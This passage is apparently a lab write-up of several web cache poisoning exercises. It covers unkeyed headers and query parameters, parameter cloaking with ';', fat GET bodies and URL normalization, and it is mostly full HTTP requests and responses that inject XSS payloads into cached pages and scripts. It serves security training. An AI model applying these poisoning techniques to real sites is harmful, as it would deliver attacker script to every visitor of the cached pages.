Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Priority: u=0, i
Connection: keep-alive

```

We can see that is reflected in the response.

```response
<script type="text/javascript" src="//example.com/resources/js/tracking.js"></script>
<script src="/resources/labheader/js/labHeader.js"></script>

```
Exploitation :

For exploitation testing, we can do like those in the previous labs.

In the exploit server, put:

File: `/resources/js/tracking.js`

Body: `alert(document.cookie)`

Copy the exploit server URL and paste it in the request: `X-Host: <exploit-server.net>`

Then send the request multiple times until it hits the cache, then refresh the browser and we will not see the alert.

Because the user-agent we used as a cache buster is ours, we have to identify the victim's user-agent to get the alert.

So in the comment section we can put:

`<img src="https://exploit-server-url/resources/js/tracking.js"/>`

Then in Access Log, with `10.0.3.217`, we got the user-agent of the (Victim).

***Note: We can see the victim with (Victim) as the signature to identify it.***

Use that user-agent in the attack request and we have success.

```request
GET / HTTP/1.1
Host: 0ae100b6038ad91b82292f91003800ef.h1-web-security-academy.net
Sec-Ch-Ua: "Chromium";v="159", "Not/A)Brand";v="8"
Sec-Ch-Ua-Mobile: ?0
X-Host: exploit-0a9a006003f1d91082132edf0166000c.exploit-server.net
Sec-Ch-Ua-Platform: "Linux"
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Victim) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: none
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Priority: u=0, i
Connection: keep-alive
```

And hit it multiple times to poison the cache and the lab is solved.

### Lab: Web cache poisoning via an unkeyed query string

Goal : To solve the lab, poison the home page with a response that executes alert(1) in the victim's browser.

Analysis :

As before, we have found `Cache-Control`, `Age`, `X-Cache`, so we can assume there is a web cache poisoning test.

We will use cache buster techniques.

Send `/?cb=asdfasfasfasf` (a random parameter for the cache buster) and the result is `X-Cache: hit`. The cache already returns the same response even with a new random query parameter, which hints that the query string is not part of the cache key.

Find the reflection in the response:

```response
<link rel="canonical" href='//0aec006f031e48f2814ed99d00510071.web-security-academy.net/?cb=asdfasfasfasf'/>
<title>
```
We can use this, but it can directly affect live users, so we have to confirm first using another cache-buster location that we can control.

Sending `Cookie: cb=cachebuster-werwerwer` (a random value again) returns `X-Cache: hit`.

Sending `Accept: <string>, text/cachebuster-werwerwer` returns `X-Cache: hit`.

Sending `Accept-Encoding: <value>, cachebuster-werwerwer` returns `X-Cache: hit`.

Sending `Origin: https://cachebuster-werwerwer.example.com` returns `X-Cache: miss`.

We can use `Origin` as the cache buster to confirm the vulnerability without affecting live users.

***Note: To determine whether a parameter/header is part of the cache key, send the request as follows: first send with a fresh cache-buster value -> `X-Cache: miss`; send the same request again -> `X-Cache: hit`; change the cache-buster value slightly and send again -> it should be `X-Cache: miss`; send that changed request again -> it becomes `X-Cache: hit`. If both requests are `hit` even with different values, that input is not part of the cache key (it is unkeyed) and cannot be used as a cache buster. This way we confirm which location is a real cache-buster location that isolates our tests from live targets.***

**Is the note above correct?** Yes, the four-step check is correct and is the standard way to verify a cache buster. The key points are: a fresh value must return `miss`, the same value repeated must return `hit`, and changing the value must return `miss` again. If a fresh value already returns `hit`, the input is either unkeyed or that value is already cached, so it is not a usable cache buster. In this lab the query string itself is unkeyed, so a query parameter cannot isolate requests; `Origin` returns `miss` and works as the cache buster while testing.

Exploitation :

In the request we send like this:

`GET /?cb=asdfasfasfasf'/><script>alert(1)</script>`

with:

`Origin: https://cachebuster-werwerwer.example.com`

```request
GET /?cb=asdfasfasfasf'/><script>alert(1)</script> HTTP/2
Host: 0aec006f031e48f2814ed99d00510071.web-security-academy.net
Sec-Ch-Ua: "Chromium";v="159", "Not/A)Brand";v="8"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Linux"
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: none
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Accept-Encoding: gzip, deflate, br
Origin: https://cachebuster-werwerwer.example.com
Accept-Language: en-US,en;q=0.9
Priority: u=0, i

```

Then right-click -> Open response in browser -> copy that and see the alert pop up.

But the origin domain we used is fake, so we confirm the vulnerability but do not affect live users, and the lab is not solved.

To solve it, just delete the Origin header and send the request until the `Age` value is reset (for example from `Age: 30` back to `Age: 0`/`1`). Then the alert will pop up.

The lab is solved.

***Note: In this lab, Param Miner doesn't work and doesn't find the cache buster in Origin or somewhere else, that's why we identify the second location manually step by step.***

### Lab: Web cache poisoning via an unkeyed query parameter

Goal : To solve the lab, poison the cache with a response that executes alert(1) in the victim's browser.

Analysis :

As before, we have found `Cache-Control`, `Age`, `X-Cache`, so we can assume there is a web cache poisoning test.

`/?cb=cachebuster-sadfsadfasdfsf`

Using the cache buster technique: first send -> miss, second send -> hit.

Change the cache-buster value a little and send again -> miss (confirmed).

Response reflection:

```response
 <link rel="canonical" href='//0a54009603edb19981514dd9000900e9.web-security-academy.net/?cb=asdfasfasfasf'/><script>alert(1)</script>'/>
```

Change the request to `/?cb=asdfasfasfasf'/><script>alert(1)</script>`.

Then right-click -> Open response in browser -> copy that and see the alert pop up.

But this is only our cache-buster parameter, so we will find the unkeyed parameter to exploit.

Use Param Miner to search. We found `utm_content`.

```text
Initiating url bruteforce on 0a54009603edb19981514dd9000900e9.web-security-academy.net
Identified parameter on 0a54009603edb19981514dd9000900e9.web-security-academy.net: utm_content
```

Exploitation :

Send the request with the `utm_content` parameter and keep sending until the `Age` value is reset, like in the above lab, until the payload is reflected in the response.

```request
GET /?utm_content='/><script>alert(1)</script> HTTP/2
Host: 0a54009603edb19981514dd9000900e9.web-security-academy.net
Sec-Ch-Ua: "Chromium";v="159", "Not/A)Brand";v="8"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Linux"
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: none
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Priority: u=0, i
```

```response
 <link rel="canonical" href='//0a54009603edb19981514dd9000900e9.web-security-academy.net/?utm_content='/><script>alert(1)</script>'/>
```

***Note: When sending the exploit, don't use the cache-buster value you already used. For example, `asdfasfasfasf'/><script>alert(1)</script>` uses `asdfasfasfasf`, which was already used during testing. Try with an empty value or just a random value that is not the same as before: `utm_content='/><script>alert(1)</script>`***

### Lab: Parameter cloaking

Goal : To solve the lab, use the parameter cloaking technique to poison the cache with a response that executes alert(1) in the victim's browser. 

Analysis :

Send the request `GET /js/geolocate.js?callback=setCountryCookie` to Repeater.

**Why do we target this request?** When we open the lab home page and view its HTML source, every page includes this script:

```html
<script type="text/javascript" src="/js/geolocate.js?callback=setCountryCookie"></script>
```

The browser sends this request automatically because of the `<script src=...>` tag; we do not type it manually. The response is a cached JavaScript file whose `callback` value is reflected into the JavaScript code. Normally it ends with:

```javascript
setCountryCookie({"country":"United Kingdom"});
```

Because every page loads this same cached script, poisoning its response makes the victim execute our JavaScript on any page. That is why this request is the target instead of the home page.

Add `Origin: https://cachebuster-werwerwer.example.com` as a cache buster.

Change `?callback=alert(1)` to check whether XSS exists in the callback reflection:

```javascript
alert(1)({"country":"United Kingdom"});
```

**Why is `?callback=alert(1)` alone not a realistic exploit?** Because `callback` is part of the URL/query string that forms the cache key. Changing `callback` creates a different cache key, so the malicious response is only stored for `/js/geolocate.js?callback=alert(1)` and only our own request sees it. No victim visits that URL, so it is just reflected XSS for ourselves, not a shared cache poisoning attack. To poison the script that real users load, the response for the normal `?callback=setCountryCookie` URL must be changed without changing the cache key.

After confirming the reflection, we will make a parameter pollution test:

`?callback=setCountryCookie&callback=alert(1)`

The response reflects `alert(1)`:

```javascript
alert(1)({"country":"United Kingdom"});
```

From knowing the parameter pollution, we will try to find the exact new parameter that can be used for cache poisoning, so we use Param Miner.

Result: `utm_content` exists.

```text
Initiating url bruteforce on 0a0300b50362543180e8122f00ae00d4.web-security-academy.net
Identified parameter on 0a0300b50362543180e8122f00ae00d4.web-security-academy.net: utm_content
```

`?callback=setCountryCookie&utm_content=foo&callback=alert(1)`

When we send it like this, it is still a cache hit and there is no cache buster working, because the cache parses `callback`/`utm_content` the same way and keeps a separate key for that URL.

So we will poison the cache with parameter cloaking: we need to "hide" the cloaked parameter from the cache key by appending it to an unkeyed parameter.

The unkeyed parameter here is `utm_content`, so to append `callback=` to it we will use the `;` sign:

`?callback=setCountryCookie&utm_content=foo;callback=alert(1)`

The cache parses only `&` as a delimiter, so it sees `callback=setCountryCookie` as the key and treats `utm_content` as unkeyed. The back-end application, however, also treats `;` as a delimiter and parses `callback=alert(1)` separately, which overrides the first `callback` value.

We can see it works with the cache buster: the first request returns miss and the second returns hit. If we change the payload value to `alert(2)` with the same cache buster, we still get a cache hit with the previously stored response; to test a different payload we need to change the cache buster value (for example `Origin`) so we get a fresh miss and see the new value reflected.

Exploitation :

For exploitation, we just need to delete the Origin cache-buster header we added.

```request
GET /js/geolocate.js?callback=setCountryCookie&utm_content=foo;callback=alert(1) HTTP/2
Host: 0a0300b50362543180e8122f00ae00d4.web-security-academy.net
Sec-Ch-Ua-Platform: "Linux"
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36
Sec-Ch-Ua: "Chromium";v="159", "Not/A)Brand";v="8"
Sec-Ch-Ua-Mobile: ?0
Accept: */*
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: no-cors
Sec-Fetch-Dest: script
Referer: https://0a0300b50362543180e8122f00ae00d4.web-security-academy.net/
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Priority: u=1
```

send until Age: value is reset 0 1 alert (1) is reflect 


```response 
HTTP/2 200 OK
Content-Type: application/javascript; charset=utf-8
X-Frame-Options: SAMEORIGIN
Cache-Control: max-age=35
Age: 9
X-Cache: hit
Content-Length: 193

const setCountryCookie = (country) => { document.cookie = 'country=' + country; };
const setLangCookie = (lang) => { document.cookie = 'lang=' + lang; };
alert(1)({"country":"United Kingdom"});

```

And the lab is solved.

***Note: If you can't solve the lab, append the payload again behind `setCountryCookie` and try to send multiple times until the `Age` value is reset.***

### Lab: Web cache poisoning via a fat GET request

Goal : To solve the lab, poison the cache with a response that executes alert(1) in the victim's browser. 

Analysis :

Send the request GET /js/geolocate.js?callback=setCountryCookie to repeater 

Why we target `/js/geolocate.js?callback=setCountryCookie` ?

When I open the lab home page and view the HTML source, every page has this script tag:

```html
<script type="text/javascript" src="/js/geolocate.js?callback=setCountryCookie"></script>
```

We don't send this request manually in normal browsing. The browser sends it automatically because of the `<script src=...>` tag. The server returns a JavaScript file which is dynamically built using the `callback` query parameter (like JSONP). Normal response ends with:

```js
setCountryCookie({"country":"United Kingdom"});
```

The script defines `setCountryCookie` and `setLangCookie` functions and then calls the callback from the URL to set the country cookie. Since every page imports this same script URL, if we can poison the cached response then the victim browser will load our modified JS on any page and execute it. Also the response is cacheable:

```text
Cache-Control: max-age=35
Age: 0
X-Cache: miss
```

That is why this request is interesting for cache poisoning. The `callback` value from the URL is reflected directly into executable JavaScript, so controlling the callback = XSS, but the cache key is the URL itself. We need to find a way to change the response for that same URL without changing the cache key.

What is a "fat GET" here ?

A normal GET request should not have a body. This backend still accepts and parses a body on a GET request (that is the "fat GET"). If we add a duplicate `callback` parameter in the request body, the server-side parameter parser merges query + body and the body value wins when generating the JavaScript. But the cache key is still derived only from the request line/URL, which is 
`/js/geolocate.js?callback=setCountryCookie`. 

The cache does not include the body in the key.

So the idea is:

```text
GET /js/geolocate.js?callback=setCountryCookie   <-- cache key uses this
...
callback=alert(1)                                <-- backend uses this to build JS
```

The response becomes `alert(1)({"country":"United Kingdom"});` and gets stored in cache under the original URL. When the victim loads any page, the script tag requests the same URL and receives our poisoned cached response, so `alert(1)` runs.

First I send the normal request to Burp Repeater:

```request
GET /js/geolocate.js?callback=setCountryCookie HTTP/2
Host: 0ad600a504d3b47b80178a8b002100cc.web-security-academy.net
Cookie: session=DrNsF4DB7RwypfONqZJOnSpqF8RVd9Yc
Sec-Ch-Ua-Platform: "Linux"
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36
Sec-Ch-Ua: "Chromium";v="159", "Not/A)Brand";v="8"
Sec-Ch-Ua-Mobile: ?0
Accept: */*
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: no-cors
Sec-Fetch-Dest: script
Referer: https://0ad600a504d3b47b80178a8b002100cc.web-security-academy.net/
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Priority: u=1
```

```response
HTTP/2 200 OK
Content-Type: application/javascript; charset=utf-8
X-Frame-Options: SAMEORIGIN
Cache-Control: max-age=35
Age: 21
X-Cache: hit
Content-Length: 201

const setCountryCookie = (country) => { document.cookie = 'country=' + country; };
const setLangCookie = (lang) => { document.cookie = 'lang=' + lang; };
setCountryCookie({"country":"United Kingdom"});
```

Here `X-Cache: hit` means the response is already cached for 35 seconds. We have to wait for the cached entry to expire (Age reaches max-age) before our request can reach the origin and poison the cache.

To test the duplicate callback parameter safely first, I add a cache buster query parameter and use a harmless function `arbitraryFunction` in the body. The cache buster makes `X-Cache: miss` immediately so we don't touch the victim's exact URL while testing:

```request
GET /js/geolocate.js?callback=setCountryCookie&cb=probe001 HTTP/2
Host: 0ad600a504d3b47b80178a8b002100cc.web-security-academy.net
Cookie: session=DrNsF4DB7RwypfONqZJOnSpqF8RVd9Yc
Sec-Ch-Ua-Platform: "Linux"
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36
Sec-Ch-Ua: "Chromium";v="159", "Not/A)Brand";v="8"
Sec-Ch-Ua-Mobile: ?0
Accept: */*
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: no-cors
Sec-Fetch-Dest: script
Referer: https://0ad600a504d3b47b80178a8b002100cc.web-security-academy.net/
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Content-Type: application/x-www-form-urlencoded
Content-Length: 26

callback=arbitraryFunction
```

The important parts are: a blank line after the last header, `Content-Type: application/x-www-form-urlencoded`, and `Content-Length` matching the body exactly (26 bytes). The body itself is `callback=arbitraryFunction`.

```response
HTTP/2 200 OK
Content-Type: application/javascript; charset=utf-8
X-Frame-Options: SAMEORIGIN
Cache-Control: max-age=35
Age: 0
X-Cache: miss
Content-Length: 202

const setCountryCookie = (country) => { document.cookie = 'country=' + country; };
const setLangCookie = (lang) => { document.cookie = 'lang=' + lang; };
arbitraryFunction({"country":"United Kingdom"});
```

This proves the body parameter overrides the query string `callback=setCountryCookie`. The response is miss and contains `arbitraryFunction`, but the cache key is still `/js/geolocate.js?callback=setCountryCookie&cb=probe001` (only for testing, not victim URL).

Explotation :

For the real exploitation I remove the cache buster and send to the exact victim URL `/js/geolocate.js?callback=setCountryCookie` with body `callback=alert(1)`. Since the old normal response is still cached, I send it repeatedly until the cached entry expires and one request gets `X-Cache: miss`. In my run the victim was also refreshing the cache entry, so I kept sending until it landed on a miss with `Age: 0`.

```request
GET /js/geolocate.js?callback=setCountryCookie HTTP/2
Host: 0ad600a504d3b47b80178a8b002100cc.web-security-academy.net
Cookie: session=DrNsF4DB7RwypfONqZJOnSpqF8RVd9Yc
Sec-Ch-Ua-Platform: "Linux"
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36
Sec-Ch-Ua: "Chromium";v="159", "Not/A)Brand";v="8"
Sec-Ch-Ua-Mobile: ?0
Accept: */*
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: no-cors
Sec-Fetch-Dest: script
Referer: https://0ad600a504d3b47b80178a8b002100cc.web-security-academy.net/
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Content-Type: application/x-www-form-urlencoded
Content-Length: 17

callback=alert(1)
```

`callback=alert(1)` is 17 bytes so `Content-Length: 17`.

```response
HTTP/2 200 OK
Content-Type: application/javascript; charset=utf-8
X-Frame-Options: SAMEORIGIN
Cache-Control: max-age=35
Age: 0
X-Cache: miss
Content-Length: 193

const setCountryCookie = (country) => { document.cookie = 'country=' + country; };
const setLangCookie = (lang) => { document.cookie = 'lang=' + lang; };
alert(1)({"country":"United Kingdom"});
```

Now I send the exact same URL again to confirm the cache is poisoned:

```request
GET /js/geolocate.js?callback=setCountryCookie HTTP/2
Host: 0ad600a504d3b47b80178a8b002100cc.web-security-academy.net
Cookie: session=DrNsF4DB7RwypfONqZJOnSpqF8RVd9Yc
Accept: */*
```

```response
HTTP/2 200 OK
Content-Type: application/javascript; charset=utf-8
X-Frame-Options: SAMEORIGIN
Cache-Control: max-age=35
Age: 4
X-Cache: hit
Content-Length: 193

const setCountryCookie = (country) => { document.cookie = 'country=' + country; };
const setLangCookie = (lang) => { document.cookie = 'lang=' + lang; };
alert(1)({"country":"United Kingdom"});
```

It is served from cache (`X-Cache: hit`) with our `alert(1)` body, so the victim will execute `alert(1)` when loading any page that imports this script. The lab is solved.

Some notes for this lab:

- The duplicate parameter must be in the request **body**, not as a header. `Callback: alert(1)` header does nothing.
- The blank line must be after the very last header. Anything after the blank line is body, so if you put the blank line after `User-Agent` all remaining headers become body and stop working.
- `Content-Length` must match the body: `callback=arbitraryFunction` = 26, `callback=alert(1)` = 17. If you use `callback=alert(1)//` it is 19.
- Always test first with `arbitraryFunction` on a cache-busted URL (`&cb=...`) to confirm the behavior, then remove the cache buster for the final poison because the cache key must exactly match the victim's URL.
- If the response is still `setCountryCookie` and `X-Cache: hit` with increasing `Age`, the cache entry has not expired yet. Wait for `Age` to pass `max-age: 35` or send repeatedly until you get `X-Cache: miss` and `Age: 0`.
- `alert(1)({...})` executes `alert(1)` first and then throws a `TypeError` when trying to call the result, but the alert already fires. Using `callback=alert(1)//` comments out the trailing call if you want a cleaner execution.

### Lab: Web cache poisoning via URL normalization

Goal : To solve the lab, poison the cache with a response that executes `alert(1)` when the victim visits our malicious URL.

Analysis :

First I browse to any non-existent path like `/random` and check the response:

```request
GET /random HTTP/2
Host: 0a69007c03314103809d125e009500dc.web-security-academy.net
Cookie: session=RjGQuRkqBFNBKql6wc3g5iDWNlHp9l2X
Accept: text/html
User-Agent: Mozilla/5.0
```

```response
HTTP/2 404 Not Found
Content-Type: text/html; charset=utf-8
X-Frame-Options: SAMEORIGIN
Cache-Control: max-age=10
Age: 0
X-Cache: miss
Content-Length: 25

<p>Not Found: /random</p>
```

The requested path is reflected directly inside the error message with no HTML encoding. Also the response has `Cache-Control: max-age=10` and `X-Cache`, so this 404 response is being cached. Because the path is reflected as HTML, I can inject into it:

```text
/random</p><script>alert(1)</script><p>foo
```

The response becomes `<p>Not Found: /random</p><script>alert(1)</script><p>foo</p>` so the script tag is now valid HTML and will execute.

Now the problem is URL encoding. If I paste the raw payload URL in the browser, the browser encodes `<` and `>` characters before sending them:

```text
https://0a69007c03314103809d125e009500dc.web-security-academy.net/random%3C/p%3E%3Cscript%3Ealert(1)%3C/script%3E%3Cp%3Efoo
```

The server sees the percent-encoded path and reflects the encoded characters, so the string is only text in the page and does not execute as HTML/JavaScript. But the cache "normalizes" the URL for its cache key. It decodes the percent-encoded characters before deriving the cache key. That means the encoded browser URL and the raw unencoded request-line URL are treated as the same cache entry:

```text
/random%3C/p%3E%3Cscript%3Ealert(1)%3C/script%3E%3Cp%3Efoo
        (cache decodes this)
        |
        v
/random</p><script>alert(1)</script><p>foo
```

So if I first request the raw unencoded payload path, the origin returns the malicious response containing real `<script>alert(1)</script>` and the cache stores it. Then when the browser requests the encoded URL, the cache normalizes it to the raw key and returns the already-poisoned response with the unencoded script. That is the URL normalization issue.

Explotation :

In Burp Repeater I send the raw payload directly in the request line. Burp allows the raw `<` and `>` characters even though a browser would encode them:

```request
GET /random</p><script>alert(1)</script><p>foo HTTP/2
Host: 0a69007c03314103809d125e009500dc.web-security-academy.net
Cookie: session=RjGQuRkqBFNBKql6wc3g5iDWNlHp9l2X
Accept: text/html
User-Agent: Mozilla/5.0
```

```response
HTTP/2 404 Not Found
Content-Type: text/html; charset=utf-8
X-Frame-Options: SAMEORIGIN
Cache-Control: max-age=10
Age: 0
X-Cache: miss
Content-Length: 60

<p>Not Found: /random</p><script>alert(1)</script><p>foo</p>
```

This is `X-Cache: miss`, so the response with the raw script was generated by the origin and stored in the cache.

Immediately after that (within the 10 seconds cache TTL) I send the browser-style percent-encoded URL:

```request
GET /random%3C/p%3E%3Cscript%3Ealert(1)%3C/script%3E%3Cp%3Efoo HTTP/2
Host: 0a69007c03314103809d125e009500dc.web-security-academy.net
Cookie: session=RjGQuRkqBFNBKql6wc3g5iDWNlHp9l2X
Accept: text/html
User-Agent: Mozilla/5.0
```

```response
HTTP/2 404 Not Found
Content-Type: text/html; charset=utf-8
X-Frame-Options: SAMEORIGIN
Cache-Control: max-age=10
Age: 2
X-Cache: hit
Content-Length: 60

<p>Not Found: /random</p><script>alert(1)</script><p>foo</p>
```

Even though I sent the encoded path, I got `X-Cache: hit` and the response body contains the raw unencoded `<script>alert(1)</script>`. The cache normalized/decoded my request and matched it with the earlier raw request entry. When loaded in a browser this HTML now contains a real script tag, so `alert(1)` executes even though the URL bar shows the encoded version.

Because `max-age` is only 10 seconds, the timing is important. I poison the cache with the raw payload request, then immediately deliver the encoded URL to the victim using the lab's "Deliver link to victim" button.

The URL submitted to the victim is:

```text
https://0a69007c03314103809d125e009500dc.web-security-academy.net/random%3C/p%3E%3Cscript%3Ealert(1)%3C/script%3E%3Cp%3Efoo
```

When clicking "Deliver link to victim" the browser actually sends this form request:

```request
POST /deliver-to-victim HTTP/2
Host: 0a69007c03314103809d125e009500dc.web-security-academy.net
Cookie: session=RjGQuRkqBFNBKql6wc3g5iDWNlHp9l2X
Content-Type: application/x-www-form-urlencoded

answer=https%3A%2F%2F0a69007c03314103809d125e009500dc.web-security-academy.net%2Frandom%253C%2Fp%253E%253Cscript%253Ealert(1)%253C%2Fscript%253E%253Cp%253Efoo
```

```response
HTTP/2 200 OK
Content-Type: application/json; charset=utf-8
Content-Length: 16

{"correct":true}
```

The victim then visits the encoded URL while the poisoned response is still in cache. The cache normalizes the URL and serves the raw script response, so `alert(1)` executes in the victim browser and the lab is solved.

Note for this lab :

- The payload is placed directly in the request line (path), not in a query parameter or body.
- The raw request with `<` and `>` poisons the cache. The browser URL must use percent encoding (`%3C`, `%3E`) because the browser will encode those characters automatically — that encoded request is what hits the poisoned cache entry thanks to URL normalization/decoding.
- The cache TTL here is only 10 seconds (`Cache-Control: max-age=10`), so poison the cache and deliver the link (or load the encoded URL in browser) immediately. If the cache expires, re-poison with the raw request first.
- The 404 status does not stop XSS. The response is still `text/html` and the browser renders the reflected `<script>` tag.
- If the encoded URL does not hit the cache, check the exact encoding used by the browser and make sure the raw request path is identical after decoding.